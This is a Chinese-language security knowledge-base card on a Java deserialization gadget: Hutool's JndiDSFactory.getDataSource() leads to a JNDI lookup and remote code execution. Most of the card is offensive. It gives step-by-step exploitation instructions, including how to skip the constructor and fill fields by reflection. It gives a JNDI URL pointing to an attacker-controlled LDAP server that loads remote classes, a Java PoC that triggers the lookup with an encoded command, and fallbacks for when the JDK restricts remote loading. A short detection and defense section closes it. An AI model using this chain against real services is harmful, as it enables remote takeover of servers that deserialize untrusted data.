---
id: web-java-deser-hutool-jndidsfactory-getdatasource-jndi-lookup
title: Hutool JndiDSFactory.getDataSource 任意 getter JNDI sink：跳过构造断言并反射补 dsMap/url 后触发 InitialContext.lookup
type: scenario
domain: web
path: web/java/deserialization
technique: hutool-jndidsfactory-getdatasource-jndi-gadget
tags:
- java
- deserialization
- gadget
- hutool
- jndi
- getter
- lookup
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1022
  verified_at: '2026-12-10T03:55:42+08:00'
  notes: 已对照原文核对：JndiDSFactory 构造链 super("JNDI DataSource",(Class)null,setting)→Assert.notNull 抛异常、newInstanceWithoutConstructor 跳过构造器、dsMap=null NPE 需补 SafeConcurrentHashMap、url 任意非空即可、createDataSource→DbUtil.getJndiDs→InitialContext.lookup 调用栈(getJndiDs:165/createDataSource:41/82/62)与原文及截图一致，计算器(图19)为原文结果。未验证点：原文仅以直接调用 getDataSource() 证明 sink 可达，未给出完整反序列化 readObject 触发链，卡按任意 getter sink 原语定位（与同族 Hutool PooledDSFactory 卡口径一致）；PoC 中 Reflections.newInstanceWithoutConstructor 沿用原文写法，未补 import/定义。图为补读 03/13/15/17/18/19，其余为同内容调试截图策略性未读。原文未给出 hutool 版本，未设置 affected_versions 正确。
url: /docs/web/java/deserialization/web-java-deser-hutool-jndidsfactory-getdatasource-jndi-lookup/
draft: false
kb_aliases:
- JndiDSFactory getDataSource sink
- Hutool JNDI 反序列化 sink
- newInstanceWithoutConstructor 绕过 Assert.notNull
- dsMap SafeConcurrentHashMap 反射
- getter 触发 JNDI lookup
- Hutool 数据源工厂 gadget
---

## 一句话结论

classpath 存在 hutool（`cn.hutool.db`）时，`JndiDSFactory.getDataSource()` 会沿 `AbstractDSFactory.getDataSource → createDataSource → DbUtil.getJndiDs(jndiName)` 走到 `new InitialContext().lookup(jndiName)`，因此任何「能触发任意对象的任意 getter」的反序列化链（Jackson `POJONode`、`toString` 链等）只要塞入一个配置好的 `JndiDSFactory`，即可在目标 JVM 内发起 JNDI 远程加载并 RCE；难点在对象构造——正常构造器会因 `driverClass=null` 触发 `Assert.notNull` 抛异常，需要跳过构造器并反射补上 `setting`、`dsMap` 与非空 `url`。

## 原理

- **调用链**：`JndiDSFactory extends AbstractDSFactory extends DSFactory`。`getDataSource()` → `AbstractDSFactory.getDataSource(group)` → `createDataSource(group)` → `createDataSource(jdbcUrl, driver, user, pass, poolSetting)`；`JndiDSFactory` 重写的 `createDataSource` 读取 `poolSetting.getStr("jndi")`，非空即调用 `DbUtil.getJndiDs(jndiName)` → `(DataSource) new InitialContext().lookup(jndiName)`。
- **为什么是「任意 getter」sink**：`getDataSource()` 是 public、无参、`getXxx` 形式的实例方法，返回值就是建连/查 JNDI 的动作本身；Jackson Bean 序列化、`POJONode.toString()`、各类 `toString/getter` 触发链都会自动调用它，攻击者不需要应用存在 SQL 注入或 JNDI 注入点。
- **构造器障碍**：`public JndiDSFactory(Setting setting)` 调 `super("JNDI DataSource", (Class)null, setting)`，父类对 driver class 做 `Assert.notNull`，正常 `new JndiDSFactory(setting)` 直接抛 `IllegalArgumentException`。反序列化 gadget 需要可序列化的对象状态，因此改用 `Reflections.newInstanceWithoutConstructor`/`Unsafe.allocateInstance` 跳过构造器。
- **字段补全**：跳过构造器后对象字段为默认值——`dsMap=null` 会在 `getDataSource` 中 NPE，需反射写入 `new SafeConcurrentHashMap()`；`url` 为空会在 `createDataSource(jdbcUrl,...)` 处报错，随便填非空值即可（sink 在 JNDI，不依赖真实 JDBC 连接）；`setting` 必须含 `jndi=<攻击者 JNDI URL>`（如 `ldap://attacker:1389/...`）。
- **与 PooledDSFactory 链的关系**：同一族「Hutool 数据源工厂 + 任意 getter」sink，`PooledDSFactory` 走 JDBC/H2（`init=runscript`）落地命令，本卡走 JNDI `lookup` 二次加载；`SimpleDSFactory` 只初始化 driver/url、不建立连接，因此不可利用（原文验证）。
- **成立条件**：反序列化黑名单未按包封禁 `cn.hutool.db`；目标可出网访问攻击者 JNDI/LDAP 服务，或使用本地 gadget factory/JNDI 注入原语；JDK 未禁用远程 codebase 时可直接加载远程类，受限时可用本地反序列化 factory（如 Tomcat/EL 等）完成二次利用。

## 触发条件

- 目标应用存在可触发 getter 的反序列化入口（Jackson 多态/`POJONode`、任意 `toString` 链、fastjson getter 触发等），且 classpath 含 hutool `cn.hutool.db`；
- 攻击者能把 `JndiDSFactory` 对象图写入序列化流/JSON（字段可写、类型允许）；
- 目标能访问攻击者的 JNDI 服务，或目标 JDK/依赖中存在可本地利用的 JNDI factory；
- 黑名单未覆盖 hutool 数据源工厂类。

## 利用步骤

1. 构造 `Setting`：`setting.set("jndi", "ldap://attacker:1389/Basic/Command/<base64>")`（或 RMI/其它 JNDI 协议）。
2. 用 `Reflections.newInstanceWithoutConstructor(JndiDSFactory.class)`（或 `Unsafe.allocateInstance`）跳过会抛断言的构造函数。
3. 反射写入字段：`setting`（含 jndi）、`dsMap = new SafeConcurrentHashMap()`、`url = "any"`（任意非空字符串）。
4. 把该对象嵌入反序列化触发链（如 Jackson `POJONode` 包住后触发 `toString`，或任意 getter 触发链），发送给目标。
5. 目标 `getDataSource()` → `InitialContext.lookup(jndi)`，连接攻击者 LDAP/RMI 并加载远程类（或利用本地 factory）执行命令。
6. 若 JNDI 远程 codebase 被 JDK 限制，改用返回 BeanFactory/ELProcessor 等本地 gadget 的 JNDI 链，或转用 PooledDSFactory + H2 `runscript` 方案。

## PoC

```java
import cn.hutool.core.map.SafeConcurrentHashMap;
import cn.hutool.db.ds.jndi.JndiDSFactory;
import cn.hutool.setting.Setting;
import java.lang.reflect.Field;

public class JndiSinkPoC {
    public static void main(String[] args) throws Exception {
        Setting setting = new Setting();
        setting.set("jndi", "ldap://127.0.0.1:1389/Basic/Command/Y2FsYw==");
        setting.set("url", "anyisok");                 // sink 在 JNDI，url 任意非空即可

        // 跳过构造器（正常构造会因 driverClass=null 触发 Assert.notNull）
        JndiDSFactory factory = Reflections.newInstanceWithoutConstructor(JndiDSFactory.class);
        setField(factory, "setting", setting);
        setField(factory, "dsMap", new SafeConcurrentHashMap());

        factory.getDataSource();                        // 触发 InitialContext.lookup -> JNDI RCE
    }

    static void setField(Object obj, String name, Object val) throws Exception {
        Class<?> c = obj.getClass();
        while (c != null) {
            try {
                Field f = c.getDeclaredField(name);
                f.setAccessible(true); f.set(obj, val); return;
            } catch (NoSuchFieldException e) { c = c.getSuperclass(); }
        }
    }
}
```

```text
调用栈（原文）：
getJndiDs:165, DbUtil (cn.hutool.db)
createDataSource:41, JndiDSFactory (cn.hutool.db.ds.jndi)
createDataSource:122, AbstractDSFactory (cn.hutool.db.ds)
getDataSource:82, AbstractDSFactory (cn.hutool.db.ds)
getDataSource:62, DSFactory (cn.hutool.db.ds)
```

## 变体与关联

- [[web-java-deser-hutool-pooleddsfactory-getdatasource-h2-runscript]] 是同一族 getter sink 的 JDBC/H2 分支（`PooledDSFactory.getDataSource → H2 init=runscript`），构造上同样常用 `allocateInstance` + 反射填 `setting/dsMap`；本卡是 JNDI `lookup` 分支，sink 目的地与载荷形态不同。
- [[web-java-deser-rmiconnector-jndi-findrmiserverjndi]]、[[web-java-deser-jackson-logback-jndiconnectionsource-lookup]] 是其它组件上的 JNDI lookup sink，可对照触发点与 JDK 限制。
- 变体：`SimpleDSFactory` 只做 driver 识别与 `Class.forName`，不建立连接，原文验证不可利用；若需要非 JNDI 的本地利用，可换 Pooled/其它数据源工厂。
- 边界：JDK 8u191+/更高版本对远程 codebase 的限制会影响直接加载；黑名单按包封禁 hutool 时需换 sink；`setting` 字段名/位置随 hutool 版本可能变化。

## 检测与防御

- 检测：反序列化入口日志出现 `cn.hutool.db.ds.jndi.JndiDSFactory`/`cn.hutool.db` 类；JVM 发起指向外部 LDAP/RMI 端口（1389/1099 等）的 JNDI 连接；进程内出现 `InitialContext.lookup` 调用栈。
- 防御：反序列化白名单化（不要只黑名单 CC/CB/JDK 链），把 hutool `db` 包整体禁用；升级 hutool 并移除不必要的连接池/数据源工厂暴露；JDK 保持较新版本并禁用远程 codebase（`com.sun.jndi.ldap.object.trustURLCodebase=false`）；限制应用出网与 JNDI 协议。
- 响应：发现该类进入反序列化流时按入侵告警处理，排查后续 JNDI 连接与命令执行痕迹，轮换相关凭据并重启应用。
